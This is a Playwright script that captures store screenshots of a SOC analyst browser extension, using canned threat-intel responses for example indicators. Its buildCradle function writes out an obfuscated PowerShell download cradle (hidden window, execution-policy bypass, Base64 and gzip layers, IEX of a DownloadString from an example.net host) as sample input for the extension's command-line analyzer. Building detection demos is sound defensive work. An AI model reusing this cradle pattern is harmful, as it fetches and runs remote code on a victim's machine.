// SOC Analyst Toolkit — Chrome Web Store screenshots (v0.7.0 set)
//
// Reproduce the full upload set (run from the repo root, clean git tree):
//
//   bash scripts/build-store-package.sh       # -> dist/staging (the packaged extension)
//   node screenshots/take.js                  # -> screenshots/01..08-*.png
//   bash scripts/make-store-jpegs.sh          # -> screenshots/store/screenshot-1..8.jpg
//   node scripts/capture-feature-shots.js     # -> screenshots/09-side-panel.png + store/screenshot-9.jpg
//   node screenshots/take.js --promo          # -> tools/store-assets/small-promo.png (440x280), marquee.png (1400x560)
//
// `playwright` must be resolvable: `npm install && npx playwright install chromium`,
// or point NODE_PATH at a checkout that has it, e.g.
//   export NODE_PATH=/path/to/analyst-toolkit/node_modules
// HEADED=1 shows the browser while capturing.
//
// What it does: loads dist/staging unpacked in Playwright's Chromium
// (headless; new headless supports extensions), drives the real popup at its
// 800x600 size with deviceScaleFactor 2 in the default Arc theme, and
// captures 01..08. Nothing talks to the network: the service worker's fetch
// is replaced with canned provider responses (VirusTotal, MalwareBazaar,
// URLhaus, RDAP, DoH) for the documentation-only sample in
// tools/store-assets/sample-alert-v0.7.txt, so enrichment runs through the
// real background.js parsing and caching code without API keys. A request
// the stub does not recognise fails and is reported, so a missed host can
// never turn into a real call.

let chromium;
try {
  ({ chromium } = require('playwright'));
} catch (e) {
  console.error('Playwright is not installed. Run: npm install && npx playwright install chromium (or set NODE_PATH)');
  process.exit(1);
}
const path = require('path');
const fs = require('fs');
const os = require('os');
const zlib = require('zlib');
const { execFileSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..');
const EXT_PATH = path.join(ROOT, 'dist', 'staging');
const OUT_DIR = __dirname;
const ASSETS = path.join(ROOT, 'tools', 'store-assets');
const SAMPLE = fs.readFileSync(path.join(ASSETS, 'sample-alert-v0.7.txt'), 'utf8').trim();
// Domain-only input for the graph shot: few enough nodes for legible labels,
// and the passive-DNS/DNS pivots share IPs so everything is one cluster.
const GRAPH_INPUT = [
  'C2 domains seen in proxy logs for WS-FIN-042 and FS-01:',
  '  update-check[.]example[.]net',
  '  cdn-sync[.]example[.]org',
  '  files-drop[.]example[.]com',
].join('\n');
// Mixed input for the allowlist shot: each known-good row carries a different reason.
const ALLOWLIST_INPUT = [
  'Beacon from WS-FIN-042 (10.20.30.40) to cdn-sync[.]example[.]org; share fs-01.corp.example.com',
  'Connectivity check before C2: www.msftncsi.com',
  'Resolver 192.0.2.53, loader SHA256 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08',
].join('\n');
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// Encoded PowerShell cradle for the Command Line Analyzer shot: -enc wraps a
// script that gunzips a second Base64 blob holding the download cradle.
function buildCradle() {
  const stage2 = "IEX (New-Object Net.WebClient).DownloadString('https://update-check.example.net/s2.ps1')";
  const gz = zlib.gzipSync(Buffer.from(stage2, 'utf8')).toString('base64');
  // Quoted method name: `]::FromBase64String` currently also yields a bogus
  // "::f" IPv6 indicator in the analyzer, which must not appear in a store shot.
  const stage1 = `$s=[IO.MemoryStream]::new([Convert]::'FromBase64String'('${gz}'));` +
    "IEX ([IO.StreamReader]::new([IO.Compression.GzipStream]::new($s,'Decompress'))).ReadToEnd()";
  return 'powershell.exe -NoP -NonI -W Hidden -Exec Bypass -enc ' + Buffer.from(stage1, 'utf16le').toString('base64');
}

// Canned provider data keyed by indicator (all documentation / example values).
const FAKE = {
  hash: {
    '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08': {
      vt: { malicious: 48, suspicious: 2, undetected: 21, harmless: 0, name: 'svch0st.exe', type: 'Win32 EXE', tags: ['peexe', 'downloader', 'detect-debug-environment'], size: 284672 },
      mb: { signature: 'DemoLoader', file_type: 'exe', file_name: 'svch0st.exe', delivery_method: 'email_attachment', tags: ['exe', 'loader', 'powershell'] },
    },
    'b5bb9d8014a0f9b1d61e21e796d78dccdf1352f23cd32812f4850b878ae4944c': {
      vt: { malicious: 41, suspicious: 1, undetected: 28, harmless: 0, name: 'stage-sync.dll', type: 'Win32 DLL', tags: ['pedll', 'exfiltration'], size: 151040 },
      mb: { signature: 'DemoStealer', file_type: 'dll', file_name: 'stage-sync.dll', delivery_method: 'other', tags: ['dll', 'stealer'] },
    },
  },
  domain: {
    'update-check.example.net': { vt: { malicious: 10, suspicious: 2, undetected: 60, harmless: 18 }, ips: ['198.51.100.23'], registeredDaysAgo: 12 },
    'cdn-sync.example.org': { vt: { malicious: 12, suspicious: 3, undetected: 57, harmless: 18 }, ips: ['203.0.113.77', '198.51.100.23'], registeredDaysAgo: 9 },
    'files-drop.example.com': { vt: { malicious: 7, suspicious: 2, undetected: 63, harmless: 18 }, ips: ['203.0.113.77', '192.0.2.44'], registeredDaysAgo: 23 },
  },
  url: {
    'https://update-check.example.net/api/v2/beacon': { vt: { malicious: 9, suspicious: 1, undetected: 60, harmless: 20 }, urlhaus: { threat: 'malware_download', tags: ['DemoLoader', 'ps1'], url_status: 'online' } },
  },
};

// Runs inside the extension service worker. Replaces fetch with canned
// responses; unknown hosts reject.
function installFakeFetch(fake) {
  if (self.__atkFakeFetch) return 'already';
  const day = 86400000;
  const json = (obj, status = 200) => new Response(JSON.stringify(obj), { status, headers: { 'content-type': 'application/json' } });
  const iso = (msAgo) => new Date(Date.now() - msAgo).toISOString();
  const b64urlDecode = (s) => { try { return atob(s.replace(/-/g, '+').replace(/_/g, '/')); } catch (e) { return ''; } };
  self.__atkUnmatched = [];
  // Demo keys have no real quota: lift the per-provider limiter (VirusTotal's
  // free tier is 4 req/min) so every canned lookup completes in one run.
  try { rateLimiter.acquire = async () => true; } catch (e) { /* not exposed */ }
  self.fetch = async (input, init = {}) => {
    const url = new URL(typeof input === 'string' ? input : input.url);
    const host = url.hostname;
    const body = typeof init.body === 'string' ? init.body : '';
    if (host === 'www.virustotal.com') {
      let m;
      if ((m = url.pathname.match(/^\/api\/v3\/files\/(.+)$/))) {
        const f = fake.hash[decodeURIComponent(m[1]).toLowerCase()];
        if (!f) return json({ error: { code: 'NotFoundError' } }, 404);
        const v = f.vt;
        return json({ data: { attributes: {
          last_analysis_stats: { malicious: v.malicious, suspicious: v.suspicious, undetected: v.undetected, harmless: v.harmless },
          meaningful_name: v.name, type_description: v.type, tags: v.tags, size: v.size,
          first_submission_date: Math.floor((Date.now() - 3 * day) / 1000), last_submission_date: Math.floor((Date.now() - 2 * 3600e3) / 1000), times_submitted: 17,
        } } });
      }
      if ((m = url.pathname.match(/^\/api\/v3\/domains\/([^/]+)\/resolutions$/))) {
        const d = fake.domain[decodeURIComponent(m[1])];
        return json({ data: (d ? d.ips : []).map((ip, i) => ({ attributes: { ip_address: ip, last_seen: Math.floor((Date.now() - (i + 1) * day) / 1000) } })) });
      }
      if ((m = url.pathname.match(/^\/api\/v3\/domains\/([^/]+)$/))) {
        const d = fake.domain[decodeURIComponent(m[1])];
        return json({ data: { attributes: { last_analysis_stats: d ? d.vt : { malicious: 0, suspicious: 0, undetected: 70, harmless: 20 } } } });
      }
      if ((m = url.pathname.match(/^\/api\/v3\/urls\/(.+)$/))) {
        const u = fake.url[b64urlDecode(m[1])];
        if (!u) return json({ error: { code: 'NotFoundError' } }, 404);
        return json({ data: { attributes: { last_analysis_stats: u.vt, categories: { Demo: 'malware sites' }, title: '' } } });
      }
    }
    if (host === 'mb-api.abuse.ch') {
      const h = new URLSearchParams(body).get('hash') || '';
      const f = fake.hash[h.toLowerCase()];
      if (!f) return json({ query_status: 'file_is_unknown' });
      return json({ query_status: 'ok', data: [{ ...f.mb, first_seen: iso(3 * day).replace('T', ' ').slice(0, 19), last_seen: iso(2 * 3600e3).replace('T', ' ').slice(0, 19) }] });
    }
    if (host === 'urlhaus-api.abuse.ch') {
      const u = fake.url[new URLSearchParams(body).get('url') || ''];
      if (!u) return json({ query_status: 'no_results' });
      return json({ query_status: 'ok', threat: u.urlhaus.threat, tags: u.urlhaus.tags, url_status: u.urlhaus.url_status, date_added: iso(2 * day).replace('T', ' ').slice(0, 19) + ' UTC' });
    }
    if (host === 'rdap.org') {
      const name = decodeURIComponent(url.pathname.replace(/^\/domain\//, ''));
      const d = fake.domain[name];
      if (!d) return json({ errorCode: 404 }, 404);
      return json({
        objectClassName: 'domain', ldhName: name, status: ['client transfer prohibited'],
        events: [
          { eventAction: 'registration', eventDate: iso(d.registeredDaysAgo * day) },
          { eventAction: 'expiration', eventDate: new Date(Date.now() + (365 - d.registeredDaysAgo) * day).toISOString() },
          { eventAction: 'last changed', eventDate: iso((d.registeredDaysAgo - 1) * day) },
        ],
        entities: [{ roles: ['registrar'], handle: '9999', vcardArray: ['vcard', [['version', {}, 'text', '4.0'], ['fn', {}, 'text', 'Example Registrar, Inc.']]] }],
        nameservers: [{ ldhName: 'ns1.example.net' }, { ldhName: 'ns2.example.net' }],
      });
    }
    if (host === 'cloudflare-dns.com' || host === 'dns.google') {
      const name = url.searchParams.get('name');
      const type = url.searchParams.get('type');
      const d = fake.domain[name];
      const codes = { A: 1, AAAA: 28, MX: 15, NS: 2, TXT: 16 };
      let answers = [];
      if (d && type === 'A') answers = d.ips.slice(0, 1).map((ip) => ({ name, TTL: 300, data: ip }));
      if (d && type === 'NS') answers = ['ns1.example.net.', 'ns2.example.net.'].map((ns) => ({ name, TTL: 3600, data: ns }));
      return json({ Status: d ? 0 : 3, Answer: answers.map((a) => ({ ...a, type: codes[type] })) });
    }
    self.__atkUnmatched.push(url.href);
    throw new TypeError('screenshot stub: no canned response for ' + host);
  };
  self.__atkFakeFetch = true;
  return 'installed';
}

async function shot(page, file, opts = {}) {
  await page.mouse.move(400, 28); // park the pointer on the title bar: no hover states
  await sleep(150);
  await page.screenshot({ path: path.join(OUT_DIR, file), ...opts });
  console.log(`[ok] ${file}`);
}

// Scroll the popup's scrolling ancestor so `selector` sits `offset` css px
// below the top of that scroller's visible area.
async function scrollTo(page, selector, offset = 0, align = 'top') {
  await page.evaluate(({ selector, offset, align }) => {
    const el = document.querySelector(selector);
    if (!el) throw new Error('scrollTo: missing ' + selector);
    let sc = el.parentElement;
    while (sc && sc !== document.body && sc !== document.documentElement) {
      const cs = getComputedStyle(sc);
      if (/(auto|scroll)/.test(cs.overflowY) && sc.scrollHeight > sc.clientHeight) break;
      sc = sc.parentElement;
    }
    if (!sc || sc === document.body || sc === document.documentElement) sc = document.scrollingElement;
    const box = sc === document.scrollingElement ? { top: 0, bottom: window.innerHeight } : sc.getBoundingClientRect();
    const r = el.getBoundingClientRect();
    sc.scrollTop += align === 'bottom' ? r.bottom - (box.bottom - offset - 8) : r.top - box.top - offset;
  }, { selector, offset, align });
  await sleep(250);
}

async function analyze(page, text) {
  await page.fill('#iocInput', text);
  await page.click('#analyzeBtn');
  await page.waitForFunction(() => document.querySelectorAll('#iocResults .ioc-item:not(.empty-state)').length > 0, null, { timeout: 10000 });
  await sleep(1200);
}

const clearToasts = (page) => page.evaluate(() => document.querySelectorAll('.notification').forEach((n) => n.remove()));

async function renderPromos(context) {
  const page = await context.newPage();
  for (const [name, w, h] of [['small-promo', 440, 280], ['marquee', 1400, 560]]) {
    await page.setViewportSize({ width: w, height: h });
    // Load the SVG by file URL so its relative icon href resolves.
    await page.goto('file://' + path.join(ASSETS, `${name}.svg`));
    await page.waitForFunction(() => [...document.querySelectorAll('image')].length === 0 || document.readyState === 'complete');
    await sleep(500);
    // deviceScaleFactor is 2 for the popup shots; render promos at 1x so the
    // PNG is exactly the store size.
    const buf = await page.screenshot({ clip: { x: 0, y: 0, width: w, height: h }, scale: 'css' });
    fs.writeFileSync(path.join(ASSETS, `${name}.png`), buf);
    console.log(`[ok] tools/store-assets/${name}.png (${w}x${h})`);
  }
  await page.close();
}

(async () => {
  const promoOnly = process.argv.includes('--promo');
  if (!promoOnly && !fs.existsSync(path.join(EXT_PATH, 'manifest.json'))) {
    console.error('dist/staging missing: run bash scripts/build-store-package.sh first');
    process.exit(1);
  }
  const userDataDir = fs.mkdtempSync(path.join(process.env.TMPDIR || os.tmpdir(), 'atk-shots-'));
  // Spell-check squiggles under IOCs are noise in a store shot: turn the
  // browser's spell checker off in the throwaway profile.
  fs.mkdirSync(path.join(userDataDir, 'Default'), { recursive: true });
  fs.writeFileSync(path.join(userDataDir, 'Default', 'Preferences'), JSON.stringify({
    browser: { enable_spellchecking: false }, spellcheck: { dictionaries: [], use_spelling_service: false },
  }));
  const context = await chromium.launchPersistentContext(userDataDir, {
    channel: 'chromium', // Playwright's own Chromium; its new headless mode loads extensions
    headless: !process.env.HEADED,
    viewport: { width: 800, height: 600 }, // the toolbar popup's real size
    deviceScaleFactor: 2,
    args: promoOnly ? [] : [`--disable-extensions-except=${EXT_PATH}`, `--load-extension=${EXT_PATH}`],
  });
  const problems = [];
  try {
    if (promoOnly) { await renderPromos(context); return; }

    let [sw] = context.serviceWorkers();
    if (!sw) sw = await context.waitForEvent('serviceworker', { timeout: 15000 });
    const extId = sw.url().split('/')[2];
    const popupUrl = `chrome-extension://${extId}/popup.html`;
    console.log(`[info] extension id: ${extId}`);
    console.log('[info] fetch stub:', await sw.evaluate(installFakeFetch, FAKE));

    const page = await context.newPage();
    page.on('console', (msg) => { if (msg.type() === 'error' || msg.type() === 'warning') problems.push(`[console.${msg.type()}] ${msg.text()}`); });
    page.on('pageerror', (err) => problems.push(`[pageerror] ${err.message}`));

    // Seed state the way a configured install would have it: demo API keys
    // (never sent anywhere: fetch is stubbed), keyless/IP providers off so
    // every source card shown is one the stub answers, and consent already
    // given (the consent modal is a one-time gate, not a feature to show).
    await page.goto(popupUrl);
    await page.waitForSelector('#iocInput');
    await page.evaluate(() => new Promise((r) => chrome.storage.local.set({
      virustotalApiKey: 'demo-not-a-real-key',
      abusechApiKey: 'demo-not-a-real-key',
      enrichmentProviders: { urlscan: false, phishtank: false, crtsh: false, ipinfo: false, abuseipdb: false, ipaddressto: false, scamalytics: false },
      socConsent: { enrichment: true, askAi: true },
    }, r)));
    await page.reload();
    await page.waitForSelector('#iocInput');
    await page.waitForFunction(() => typeof window.vis !== 'undefined', null, { timeout: 10000 }).catch(() => {});
    await sleep(500);

    // Allowlist the internal estate through the real Settings card.
    await page.click('.tab-btn[data-tab="settings"]');
    await page.fill('#allowlistEntries', '# internal estate\n*.corp.example.com\n10.20.0.0/16');
    await page.click('#allowlistSaveBtn');
    // The sample uses documentation-range IPs (RFC 5737) for the C2, which the
    // built-in reserved-IP list would mark known-good. Turn that list off for
    // shots 01-05 so the C2 reads as a threat; shot 06 turns it back on.
    await page.uncheck('#allowlistBuiltinPrivateIps');
    await sleep(400);
    await page.click('.tab-btn[data-tab="ioc"]');
    await clearToasts(page);

    // ── 01 IOC analysis with verdict chips ────────────────────────────────
    await page.check('#autoEnrichToggle');
    await analyze(page, SAMPLE);
    // Auto-enrich runs per type with a rate-limit delay; wait for the chips.
    await page.waitForFunction(() => document.querySelectorAll('.row-status-chip').length >= 3, null, { timeout: 30000 })
      .catch(() => problems.push('01: fewer than 3 verdict chips'));
    await sleep(2500);
    await clearToasts(page);
    // A single-IOC batch (the hash) opens the detail panel; that is shot 02.
    await page.evaluate(() => { const p = document.getElementById('enrichmentDetailPanel'); if (p) p.style.display = 'none'; });
    await scrollTo(page, '#iocStats', 4);
    await shot(page, '01-ioc-analysis.png');

    // ── 02 enrichment detail panel (domain: VirusTotal + RDAP + DNS) ─────
    // Analysed on its own: with one result row the panel sits right under
    // the results header instead of under the sticky filter row.
    await page.click('#graphCollapseBtn'); // graph is shot 04
    await analyze(page, 'Fallback C2 from the EDR alert: cdn-sync[.]example[.]org');
    await page.waitForSelector('#enrichmentDetailPanel', { state: 'visible', timeout: 15000 });
    await page.waitForFunction(() => document.querySelectorAll('.enrichment-source-card').length >= 3, null, { timeout: 10000 })
      .catch(() => problems.push('02: fewer than 3 source cards'));
    await sleep(500);
    await clearToasts(page);
    await scrollTo(page, '#iocResults .ioc-header', 0);
    await shot(page, '02-enrichment-panel.png');
    await page.click('#graphCollapseBtn');
    await page.click('#enrichmentPanelCloseBtn').catch(() => {});
    await analyze(page, SAMPLE); // back to the alert for 07/05/08 (enrichment now comes from cache)
    await page.waitForFunction(() => document.querySelectorAll('.row-status-chip').length >= 3, null, { timeout: 30000 }).catch(() => {});
    await sleep(1500);
    await page.click('#enrichmentPanelCloseBtn').catch(() => {});
    await clearToasts(page);

    // ── 07 export menu with STIX / MISP ──────────────────────────────────
    await scrollTo(page, '#analyzeBtn', 10);
    await page.click('#actionsMenuBtn');
    await sleep(300);
    await page.evaluate(() => {
      const m = document.getElementById('actionsMenu');
      const label = [...m.querySelectorAll('.menu-group-label')].find((l) => l.textContent.trim() === 'Export');
      if (m.scrollHeight > m.clientHeight) m.scrollTop = label.offsetTop - 4;
    });
    await sleep(250);
    await shot(page, '07-export-stix-misp.png');
    await page.click('#actionsMenuBtn'); // close
    await sleep(200);

    // ── 05 Ask AI redaction preview ──────────────────────────────────────
    await page.click('#actionsMenuBtn');
    await sleep(200);
    await page.click('#askAiBtn');
    await page.waitForSelector('#askAiPreviewModal', { state: 'visible', timeout: 5000 });
    await sleep(400);
    // Scroll the prompt preview to the pasted alert so the placeholders show:
    // measure the wrapped height of the text before it, then scroll there.
    await page.evaluate(() => {
      const t = document.getElementById('askAiPreviewText');
      const full = t.value;
      const cut = full.indexOf('[EDR]');
      t.value = full.slice(0, cut);
      const before = t.scrollHeight;
      t.value = full;
      const pad = parseFloat(getComputedStyle(t).paddingTop) || 0;
      t.scrollTop = Math.max(0, before - pad * 2 - 2);
    });
    await sleep(200);
    await clearToasts(page);
    await shot(page, '05-ask-ai-redaction.png');
    await page.click('#askAiPreviewCancelBtn');
    await sleep(300);

    // ── 08 named cases + compare ─────────────────────────────────────────
    await page.uncheck('#autoEnrichToggle');
    await page.evaluate(() => { document.getElementById('casesCard').open = true; });
    await page.fill('#caseNameInput', 'INC-2041 WS-FIN-042 PowerShell cradle');
    await page.fill('#caseTagsInput', 'loader, phishing');
    await page.fill('#caseNotesInput', 'Cradle from invoice attachment; C2 update-check.example.net, fallback cdn-sync.example.org.');
    await page.click('#caseSaveBtn');
    await sleep(500);
    const followUp = SAMPLE
      .replace('SHA256: 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08', 'SHA256: b5bb9d8014a0f9b1d61e21e796d78dccdf1352f23cd32812f4850b878ae4944c')
      .replace('T1021.002', 'T1003.001, T1567.002')
      .replace('Fallback C2: cdn-sync[.]example[.]org', 'Fallback C2: cdn-sync[.]example[.]org, staging files-drop[.]example[.]com');
    await analyze(page, followUp);
    await page.fill('#caseNameInput', 'INC-2047 FS-01 follow-up');
    await page.fill('#caseTagsInput', 'lateral, exfil');
    await page.fill('#caseNotesInput', 'Same actor: new stealer DLL, LSASS access, staging host for data theft.');
    await page.click('#caseSaveNewBtn');
    await sleep(600);
    await page.evaluate(() => {
      const a = document.getElementById('caseCompareA');
      const b = document.getElementById('caseCompareB');
      const opts = [...a.options].filter((o) => o.value);
      const by = (re) => opts.find((o) => re.test(o.textContent));
      a.value = (by(/INC-2041/) || opts[1] || opts[0]).value;
      b.value = (by(/INC-2047/) || opts[0]).value;
      a.dispatchEvent(new Event('change')); b.dispatchEvent(new Event('change'));
    });
    await page.click('#caseCompareBtn');
    await sleep(600);
    // The diff lists Shared first; scroll the output to the "Only in" parts.
    await page.evaluate(() => {
      const pre = document.getElementById('caseCompareOutput');
      const lines = pre.textContent.split('\n');
      const i = lines.findIndex((l) => /^## Only in/.test(l));
      const lh = parseFloat(getComputedStyle(pre).lineHeight) || 15;
      pre.scrollTop = Math.max(0, i * lh - 2);
    });
    await clearToasts(page);
    await scrollTo(page, '#caseCompareOutput', 0, 'bottom');
    await shot(page, '08-cases-compare.png');
    await page.evaluate(() => { document.getElementById('casesCard').open = false; });

    // ── 04 IOC relation graph (network indicators + enrichment pivots) ───
    await page.check('#autoEnrichToggle');
    await analyze(page, GRAPH_INPUT);
    await page.waitForFunction(() => document.querySelectorAll('.row-status-chip').length >= 3, null, { timeout: 30000 })
      .catch(() => problems.push('04: enrichment did not finish'));
    await sleep(1500);
    await page.click('#enrichmentPanelCloseBtn').catch(() => {});
    await page.evaluate(() => { const p = document.getElementById('enrichmentDetailPanel'); if (p) p.style.display = 'none'; });
    await clearToasts(page);
    // Whole graph in view: its bottom edge just above the popup's bottom.
    await scrollTo(page, '#iocGraph', 0, 'bottom');
    await sleep(3000); // let vis-network physics settle
    const graphInfo = await page.evaluate(() => {
      // Zoom (as with the mouse wheel) onto the largest connected cluster so
      // labels are legible in the 200px-high canvas.
      const net = toolkit.iocGraph;
      const pos = net.getPositions();
      const ids = Object.keys(pos);
      const adj = new Map(ids.map((id) => [id, new Set()]));
      toolkit.graphEdges.get().forEach((e) => { adj.get(String(e.from))?.add(String(e.to)); adj.get(String(e.to))?.add(String(e.from)); });
      const seen = new Set(); let best = [];
      for (const id of ids) {
        if (seen.has(id)) continue;
        const comp = []; const stack = [id]; seen.add(id);
        while (stack.length) { const c = stack.pop(); comp.push(c); for (const n of adj.get(c) || []) if (!seen.has(n)) { seen.add(n); stack.push(n); } }
        if (comp.length > best.length) best = comp;
      }
      // Tidy the cluster the way an analyst would by dragging nodes: lay its
      // longest chain left to right and hang side branches above/below, so
      // the labels fit the 200px-high canvas without overlapping.
      const bfs = (src) => {
        const dist = new Map([[src, 0]]); const parent = new Map(); const q = [src];
        while (q.length) { const c = q.shift(); for (const n of adj.get(c)) if (!dist.has(n)) { dist.set(n, dist.get(c) + 1); parent.set(n, c); q.push(n); } }
        let far = src; dist.forEach((v, k) => { if (v > dist.get(far)) far = k; });
        return { far, parent };
      };
      const a = bfs(best[0]).far;
      const { far: b, parent } = bfs(a);
      const chain = [b]; while (chain[chain.length - 1] !== a) chain.push(parent.get(chain[chain.length - 1]));
      const placed = new Map();
      chain.forEach((id, i) => placed.set(id, { x: i * 132, y: i % 2 ? 26 : -26 }));
      let frontier = [...chain];
      while (frontier.length) {
        const next = [];
        frontier.forEach((id) => {
          const p = placed.get(id);
          [...adj.get(id)].filter((n) => !placed.has(n)).forEach((n, k) => {
            placed.set(n, { x: p.x + k * 60, y: p.y + (p.y <= 0 ? -80 : 80) });
            next.push(n);
          });
        });
        frontier = next;
      }
      // Pin the nodes where they were placed; physics keeps running so the
      // curved edges re-settle around the new positions.
      placed.forEach((p, id) => { pos[id] = p; toolkit.graphNodes.update({ id, x: p.x, y: p.y, fixed: { x: true, y: true } }); });
      net.startSimulation();
      const xs = best.map((id) => pos[id].x); const ys = best.map((id) => pos[id].y);
      const box = { minX: Math.min(...xs), maxX: Math.max(...xs), minY: Math.min(...ys), maxY: Math.max(...ys) };
      const el = document.getElementById('iocGraph');
      const w = el.clientWidth; const h = el.clientHeight;
      const scale = Math.min(1.1, (w - 170) / Math.max(1, box.maxX - box.minX), (h - 64) / Math.max(1, box.maxY - box.minY));
      net.moveTo({ position: { x: (box.minX + box.maxX) / 2, y: (box.minY + box.maxY) / 2 }, scale, animation: false });
      return { nodes: ids.length, cluster: best.length, box, w, h, scale };
    });
    if (process.env.DUMP) console.log('[graph]', JSON.stringify(graphInfo));
    await sleep(1500);
    const drift = await page.evaluate(() => {
      const p = toolkit.iocGraph.getPositions();
      const xs = Object.values(p).map((v) => v.x);
      return Math.round(Math.max(...xs) - Math.min(...xs));
    });
    if (Math.abs(drift - graphInfo.box.maxX + graphInfo.box.minX) > 20) problems.push(`04: graph layout drifted after tidy (width ${drift})`);
    await shot(page, '04-ioc-graph.png');

    // ── 06 allowlist: known-good rows + Settings card (stacked) ──────────
    await page.click('.tab-btn[data-tab="settings"]');
    await page.check('#allowlistBuiltinPrivateIps');
    await sleep(300);
    await page.click('.tab-btn[data-tab="ioc"]');
    await page.uncheck('#autoEnrichToggle');
    await analyze(page, ALLOWLIST_INPUT);
    await clearToasts(page);
    const good = await page.evaluate(() => [...document.querySelectorAll('#iocResults .ioc-item')].filter((r) => /known-good/i.test(r.innerText)).length);
    if (good < 3) problems.push(`06: only ${good} known-good rows`);
    await scrollTo(page, '#iocResults .ioc-header', 12);
    await page.mouse.move(400, 28);
    const rowsBox = await page.evaluate(() => {
      const head = document.querySelector('#iocResults .ioc-header').getBoundingClientRect();
      const rows = [...document.querySelectorAll('#iocResults .ioc-list .ioc-item')];
      const last = rows[rows.length - 1].getBoundingClientRect();
      return { x: 0, y: head.top - 6, width: 800, height: last.bottom - head.top + 12 };
    });
    const tmpA = path.join(OUT_DIR, '.06a.png');
    const tmpB = path.join(OUT_DIR, '.06b.png');
    await page.screenshot({ path: tmpA, clip: rowsBox });
    await page.click('.tab-btn[data-tab="settings"]');
    await sleep(300);
    await scrollTo(page, '#allowlistSection', 12);
    await page.mouse.move(400, 28);
    const cardBox = await page.evaluate(() => {
      const card = document.getElementById('allowlistSection').getBoundingClientRect();
      const save = document.getElementById('allowlistSaveBtn').getBoundingClientRect();
      return { x: 0, y: card.top - 6, width: 800, height: save.bottom - card.top + 14 };
    });
    await page.screenshot({ path: tmpB, clip: cardBox });
    await page.click('.tab-btn[data-tab="ioc"]');
    execFileSync('ffmpeg', ['-y', '-v', 'error', '-i', tmpA, '-i', tmpB, '-filter_complex',
      '[0]pad=iw:ih+24:0:0:color=#0d1117[a];[a][1]vstack=inputs=2', path.join(OUT_DIR, '06-allowlist-known-good.png')]);
    fs.rmSync(tmpA); fs.rmSync(tmpB);
    console.log('[ok] 06-allowlist-known-good.png');

    // ── 03 Command Line Analyzer ─────────────────────────────────────────
    await page.click('.tab-btn[data-tab="tools"]');
    await sleep(300);
    await page.fill('#cmdLineInput', buildCradle());
    await page.click('#cmdLineAnalyzeBtn');
    await page.waitForFunction(() => document.querySelectorAll('#cmdLineResults > *').length > 0, null, { timeout: 5000 });
    await sleep(400);
    // Start at the verdict line: score, then the findings and decoded layers.
    // Start at the first rule that fired inside a decoded layer, so the shot
    // shows the cradle plus both decoded layers (Base64 -> gzip).
    await page.evaluate(() => {
      const f = [...document.querySelectorAll('#cmdLineResults .cmdline-finding')]
        .find((e) => /PowerShell download cradle/.test(e.innerText));
      f.setAttribute('data-shot-anchor', 'cmd');
    });
    await scrollTo(page, '[data-shot-anchor="cmd"]', 6);
    await shot(page, '03-cmdline-analyzer.png');
    if (process.env.DUMP) console.log(await page.evaluate(() => [...document.querySelectorAll('#cmdLineResults .cmdline-finding, #cmdLineResults > *')].map((e) => Math.round(e.getBoundingClientRect().top) + ' ' + e.innerText.split('\n')[0]).join('\n')));

    const unmatched = await sw.evaluate(() => self.__atkUnmatched || []);
    if (unmatched.length) problems.push('fetch stub had no answer for: ' + unmatched.join(', '));
    await page.close();
  } finally {
    await context.close();
    fs.rmSync(userDataDir, { recursive: true, force: true });
  }
  if (problems.length) console.log('[warn]\n  ' + problems.join('\n  '));
  console.log('[done]');
})().catch((err) => {
  console.error('[fatal]', err);
  process.exit(1);
});
